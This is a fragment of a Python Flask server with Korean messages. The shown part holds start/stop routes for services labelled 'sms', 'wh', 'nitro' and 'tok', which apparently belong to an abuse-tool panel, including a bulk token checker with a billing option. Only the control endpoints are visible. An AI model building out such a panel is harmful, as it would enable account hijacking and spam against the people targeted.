        STATE["tok_running"] = True
        STATE["tok_valid"] = 0
        STATE["tok_invalid"] = 0
        STATE["tok_logs"] = []
    _log("tok", f"[*] {len(tokens)}개 검사 시작")
    _ensure_keepalive()
    asyncio.run_coroutine_threadsafe(_tok_worker(tokens, billing), _get_loop())
    return jsonify({"status": "started"})


@app.route("/api/token/stop", methods=["POST"])
def tok_stop():
    if not check_any_auth():
        return jsonify({"error": "인증 필요"}), 401
    STATE["tok_running"] = False
    _log("tok", "[*] 중지")
    return jsonify({"status": "stopped"})


@app.route("/api/stop/<svc>", methods=["POST"])
def stop_any(svc):
    if not check_auth("admin"):
        return jsonify({"error": "관리자 필요"}), 401
    if svc == "sms":
        with LOCK:
            STATE["sms_running"] = False
            STATE["sms_run_id"] = ""
        _log("sms", "[*] 관리자 중지")
    elif svc == "wh":
        STATE["wh_running"] = False
        _log("wh", "[*] 관리자 중지")
    elif svc == "nitro":
        STATE["nitro_running"] = False
        _log("nitro", "[*] 관리자 중지")
    elif svc == "tok":
        STATE["tok_running"] = False
        _log("tok", "[*] 관리자 중지")
    else:
        return jsonify({"error": "알 수 없는 서비스"}), 400
    return jsonify({"status": "stopped"})


if __name__ == "__main__":
    port = int(os.environ.get("PORT", 5000))
    app.run(host="0.0.0.0", port=port, threaded=True)
